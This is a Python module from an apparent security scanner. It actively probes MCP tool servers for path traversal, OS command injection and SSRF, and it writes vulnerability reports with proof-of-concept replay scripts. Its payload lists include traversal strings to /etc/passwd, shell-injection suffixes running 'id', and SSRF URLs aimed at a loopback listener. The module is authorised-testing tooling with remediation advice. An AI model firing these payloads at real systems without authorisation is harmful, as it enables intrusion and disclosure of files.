"""Active probing: send attack arguments to MCP tools and confirm a real effect.

The static/description audit (`mcp_core`) reads what a server shows the model. This module
tests the server's *code*: it sends path-traversal, OS-command-injection and SSRF payloads
to each string parameter and confirms exploitation only by an effect the payload itself
cannot fake -- content from outside the intended scope (`/etc/passwd`), the output of a
command the server was never asked to run (`id`), or a request arriving at a listener we
control. No proof, no finding, so false positives are near-impossible.

This is intrusive and MUST be opt-in: it is never run by the normal audit. It runs one
parameter at a time, other required parameters filled with benign values, against a target
you are authorised to test -- in practice a sandbox, against planted sentinels.

    findings = await probe_tools(client, tools)   # each: kind, tool, param, payload, proof
"""

from __future__ import annotations

import asyncio
import os
import re
import secrets
import threading
from collections.abc import Awaitable, Callable
from contextlib import contextmanager
from http.server import BaseHTTPRequestHandler, HTTPServer
from typing import Any, Iterator

from strix.tools.mcp_client import mcp_core

# Proof patterns: text that can only appear if the attack actually executed, never because
# the server echoed our payload back (the payloads below contain none of these strings).
_PASSWD = re.compile(r"root:[^\n:]*:0:[0-9]+:")        # a /etc/passwd line: arbitrary file read
_ID = re.compile(r"uid=\d+\([^)]*\)\s*gid=\d+")        # output of `id(1)`: command execution

# One benign base value per payload family, so the call is valid before we taint one argument.
_TRAVERSAL = [
    "../../../../../../../../etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",  # some servers URL-decode first
    "/etc/passwd",
]
# `id` proves execution; the arithmetic marker is a fallback where `id` is absent. The
# expected product is checked by the caller, not sent, so its presence proves evaluation.
_CMD_SUFFIXES = ["; id", "| id", "$(id)", "`id`", "& id", "\nid"]


def _cmd_payloads(base: str) -> list[str]:
    return [base + s for s in _CMD_SUFFIXES]


def _looks_stringy(schema: dict[str, Any]) -> bool:
    t = schema.get("type")
    return t == "string" or (isinstance(t, list) and "string" in t) or t is None


def _base_args(tool: mcp_core.ToolDef, param: str, value: str) -> dict[str, Any]:
    """Benign values for every required parameter, with `param` replaced by `value`."""
    args = mcp_core.sample_arguments(tool.input_schema)
    args[param] = value
    return args


def _injection_points(tool: mcp_core.ToolDef) -> list[tuple[str, Callable[[str], dict[str, Any]]]]:
    """Every place in a tool's arguments where a string payload can be injected: each
    string parameter, and each array-of-strings parameter (payload as a one-element list --
    argv arrays are where command/query servers actually take attacker input). Returns
    (label, place) pairs; place(payload) builds the full argument dict."""
    points: list[tuple[str, Callable[[str], dict[str, Any]]]] = []
    props = (tool.input_schema or {}).get("properties", {}) or {}
    for param, schema in props.items():
        if not isinstance(schema, dict):
            continue
        if _looks_stringy(schema):
            points.append((param, lambda payload, p=param: _base_args(tool, p, payload)))
        elif schema.get("type") == "array" and isinstance(schema.get("items"), dict) \
                and _looks_stringy(schema["items"]):
            points.append((f"{param}[]", lambda payload, p=param: _base_args(tool, p, [payload])))
    return points


@contextmanager
def _ssrf_listener() -> Iterator[tuple[str, set[str]]]:
    """A loopback HTTP server that records the nonces it is asked for. Yields a URL template
    containing `{nonce}` and the live set of nonces seen, so the caller fires then checks."""
    seen: set[str] = set()

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            seen.add(self.path.lstrip("/"))
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

        def log_message(self, *a: Any) -> None:  # silence
            return

    httpd = HTTPServer(("127.0.0.1", 0), Handler)
    port = httpd.server_address[1]
    thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    thread.start()
    try:
        # host.docker.internal lets a sandboxed server reach the host; harmless on loopback.
        yield f"http://{{host}}:{port}/{{nonce}}", seen
    finally:
        httpd.shutdown()
        httpd.server_close()


async def _call_text(client: Any, tool: str, args: dict[str, Any], timeout: float) -> str:
    try:
        async with mcp_core._session(client) as c:
            result = await asyncio.wait_for(c.call_tool(tool, args), timeout)
    except Exception:  # noqa: BLE001 - a crash/validation error is not a confirmed finding
        return ""
    return "\n".join(b.text for b in (result.content or []) if getattr(b, "text", None))


async def probe_tools(
    client: Any,
    tools: list[mcp_core.ToolDef],
    *,
    timeout: float = 10.0,
    ssrf_hosts: tuple[str, ...] = ("127.0.0.1", "localhost"),
    on_attempt: Callable[[dict[str, Any]], Awaitable[None]] | None = None,
) -> list[dict[str, Any]]:
    """Probe every string parameter of every tool. Returns one finding per confirmed
    exploit (kind, tool, param, payload, proof). Unconfirmed attempts yield nothing."""
    findings: list[dict[str, Any]] = []

    with _ssrf_listener() as (url_tmpl, seen):
        for tool in tools:
            for param, place in _injection_points(tool):
                # --- path traversal: proof is /etc/passwd content ---
                for payload in _TRAVERSAL:
                    args = place(payload)
                    m = _PASSWD.search(await _call_text(client, tool.name, args, timeout))
                    if m:
                        findings.append(dict(kind="path_traversal", tool=tool.name, param=param,
                                             payload=payload, proof=m.group(0), arguments=args))
                        break

                # --- command injection: proof is `id` output (or an arithmetic marker) ---
                marker = secrets.randbelow(9000) + 1000
                expected = str(marker * marker)
                arith = f"$(( {marker} * {marker} ))"
                base = os.getenv("STRIX_PROBE_CMD_BASE", "x")  # a whitelisted cmd, for restricted shells
                for payload in _cmd_payloads(base) + [f"{base}; echo {arith}"]:
                    args = place(payload)
                    out = await _call_text(client, tool.name, args, timeout)
                    m = _ID.search(out)
                    proof = m.group(0) if m else (expected if expected in out and arith not in out else None)
                    if proof:
                        findings.append(dict(kind="command_injection", tool=tool.name, param=param,
                                             payload=payload, proof=proof, arguments=args))
                        break

                # --- SSRF: proof is our listener being hit with the nonce we sent ---
                for host in ssrf_hosts:
                    nonce = secrets.token_hex(8)
                    payload = url_tmpl.format(host=host, nonce=nonce)
                    args = place(payload)
                    await _call_text(client, tool.name, args, timeout)
                    await asyncio.sleep(0.05)  # let the listener thread record the request
                    if nonce in seen:
                        findings.append(dict(kind="ssrf", tool=tool.name, param=param, payload=payload,
                                             proof="listener received the request", arguments=args))
                        break

                if on_attempt:
                    await on_attempt({"tool": tool.name, "param": param})

    # one finding per (kind, tool): the first confirmed payload is enough
    best: dict[tuple[str, str], dict[str, Any]] = {}
    for f in findings:
        best.setdefault((f["kind"], f["tool"]), f)
    return list(best.values())


# --------------------------------------------------------------------------- #
# Reports: one draft per confirmed exploit, with a PoC that replays it.
# --------------------------------------------------------------------------- #
# CVSS 3.1 vectors. These are direct code-level exploits reached over the wire with no
# agent in the loop (UI:N), unlike the poisoning findings which need an agent (UI:R).
_CVSS = {
    "command_injection": dict(attack_vector="N", attack_complexity="L", privileges_required="N",
                              user_interaction="N", scope="C", confidentiality="H",
                              integrity="H", availability="H"),
    "path_traversal": dict(attack_vector="N", attack_complexity="L", privileges_required="N",
                           user_interaction="N", scope="U", confidentiality="H",
                           integrity="N", availability="N"),
    "ssrf": dict(attack_vector="N", attack_complexity="L", privileges_required="N",
                 user_interaction="N", scope="C", confidentiality="H",
                 integrity="L", availability="N"),
}
_SEVERITY = {"command_injection": "critical", "path_traversal": "high", "ssrf": "high"}

_TEXT = {
    "command_injection": dict(
        title="OS command injection in `{tool}` (`{param}`)",
        description=("Tool `{tool}` passes its `{param}` argument into a shell command without "
                     "sanitising it, so argument text is executed as shell. Confirmed by running "
                     "`id` through the tool. (OWASP A03; CWE-78)"),
        impact=("Anyone who can call this tool runs arbitrary commands on the server host with the "
                "server's privileges: read or destroy data, pivot, install a backdoor. An AI agent "
                "connected to this server can be steered into it by poisoned input."),
        remediation=("1. Never build shell strings from arguments. Use an argument list with "
                     "`shell=False`, or a library call instead of a subprocess.\n"
                     "2. Validate the argument against a strict allowlist.\n3. Rotate any secrets "
                     "reachable from the host; assume compromise."),
    ),
    "path_traversal": dict(
        title="Path traversal / arbitrary file read in `{tool}` (`{param}`)",
        description=("Tool `{tool}` builds a filesystem path from its `{param}` argument without "
                     "containing it to the intended directory, so `../` sequences (or an absolute "
                     "path) read files outside it. Confirmed by reading `/etc/passwd`. "
                     "(OWASP A01; CWE-22)"),
        impact=("Anyone who can call this tool reads arbitrary files the server can access: source, "
                "configuration, credentials, keys. An AI agent can be steered into disclosing them."),
        remediation=("1. Resolve the final path and verify it stays within the intended root "
                     "(`realpath` + prefix check) before opening it.\n2. Reject `..`, absolute paths "
                     "and symlinks that escape the root.\n3. Serve by id from an allowlist, not by raw path."),
    ),
    "ssrf": dict(
        title="Server-side request forgery in `{tool}` (`{param}`)",
        description=("Tool `{tool}` fetches the URL in its `{param}` argument with no restriction on "
                     "the destination, so it can be aimed at internal or loopback addresses. "
                     "Confirmed: a request reached a listener under the tester's control. "
                     "(OWASP A10; CWE-918)"),
        impact=("Anyone who can call this tool makes the server issue requests to internal services "
                "and cloud metadata endpoints (e.g. 169.254.169.254) it should not reach, which can "
                "expose credentials and internal data. An AI agent can be steered into it."),
        remediation=("1. Restrict fetches to an allowlist of hosts/schemes.\n2. Resolve the host and "
                     "block private, loopback and link-local ranges (re-check after redirects).\n"
                     "3. Disable following redirects, or re-validate each hop."),
    ),
}


def _poc_script(target: Any, finding: dict[str, Any]) -> str:
    kind, tool, args = finding["kind"], finding["tool"], finding.get("arguments") or {}
    head = (f'# Reproduces a confirmed {kind} against the live MCP server.\n'
            f'# Requires: pip install "mcp>=2.3". AUTHORIZED TESTING ONLY -- runs an exploit.\n'
            f'import asyncio\n\nimport mcp\n\nTARGET = {mcp_core._target_literal(target)}\n'
            f'ARGS = {args!r}\n\n\nasync def main() -> None:\n')
    if kind == "ssrf":
        return head + (
            '    import re, threading\n'
            '    from http.server import BaseHTTPRequestHandler, HTTPServer\n'
            '    seen = []\n'
            '    class H(BaseHTTPRequestHandler):\n'
            '        def do_GET(self):\n'
            '            seen.append(self.path); self.send_response(200); self.end_headers()\n'
            '        def log_message(self, *a): pass\n'
            '    httpd = HTTPServer(("127.0.0.1", 0), H); port = httpd.server_address[1]\n'
            '    threading.Thread(target=httpd.serve_forever, daemon=True).start()\n'
            '    nonce = "poc-ssrf-proof"; url = f"http://127.0.0.1:{port}/{nonce}"\n'
            f'    old = {finding["payload"]!r}\n'
            '    def swap(v):  # replace the recorded probe URL wherever it sits (string or list item)\n'
            '        if isinstance(v, str): return url if v == old else v\n'
            '        if isinstance(v, list): return [swap(x) for x in v]\n'
            '        return v\n'
            '    args = {k: swap(v) for k, v in ARGS.items()}\n'
            '    async with mcp.Client(TARGET) as client:\n'
            f'        await client.call_tool({tool!r}, args)\n'
            '    import time; time.sleep(0.2); httpd.shutdown()\n'
            '    assert any(nonce in p for p in seen), "NOT reproduced: no request reached the listener"\n'
            f'    print("REPRODUCED: SSRF in {tool} -- server fetched our internal URL")\n\n\n'
            'asyncio.run(main())\n')
    proof = finding["proof"]
    check = ('re.search(r"root:[^\\n:]*:0:[0-9]+:", observed)' if kind == "path_traversal"
             else 're.search(r"uid=\\d+\\([^)]*\\)\\s*gid=\\d+", observed)')
    what = ("arbitrary file read (/etc/passwd)" if kind == "path_traversal"
            else "command execution (`id`)")
    return head + (
        '    import re\n'
        '    async with mcp.Client(TARGET) as client:\n'
        f'        result = await client.call_tool({tool!r}, ARGS)\n'
        '        observed = "\\n".join(b.text for b in result.content if getattr(b, "text", None))\n'
        f'    assert {check}, f"NOT reproduced: proof absent in {{observed[:200]!r}}"\n'
        f'    print("REPRODUCED: {what} in {tool}")\n'
        f'    print("  evidence:", {proof!r})\n\n\nasyncio.run(main())\n')


def to_report_drafts(findings: list[dict[str, Any]], target: Any) -> list[dict[str, Any]]:
    """Turn confirmed exploits into report drafts in the same shape as mcp_core's drafts."""
    label = mcp_core._target_label(target)
    drafts: list[dict[str, Any]] = []
    for f in findings:
        kind, tool, param, payload = f["kind"], f["tool"], f["param"], f["payload"]
        t = {k: v.format(tool=tool, param=param) for k, v in _TEXT[kind].items()}
        sev = _SEVERITY[kind]
        poc_desc = (f"1. mcp_connect to {label}\n2. mcp_invoke target_tool=`{tool}` "
                    f"arguments={f.get('arguments')}\n3. Observe the proof: {f['proof']!r}")
        drafts.append({
            "title": t["title"], "description": t["description"], "impact": t["impact"],
            "target": label,
            "technical_analysis": (f"Tool `{tool}`, parameter `{param}`.\nPayload sent: {payload!r}\n"
                                   f"Confirmed effect (verbatim from the response or listener):\n"
                                   f"{f['proof']!r}\nThis effect cannot be produced by the payload "
                                   f"being echoed back; it requires the server to have executed it."),
            "poc_description": poc_desc,
            "poc_script_code": _poc_script(target, f),
            "remediation_steps": t["remediation"],
            "endpoint": tool, "method": "tools/call",
            **_CVSS[kind],
            "detector_severity": sev,
            "issue_kind": kind, "issue_subject": tool,
            "found_by": "active_probe",
        })
    return drafts
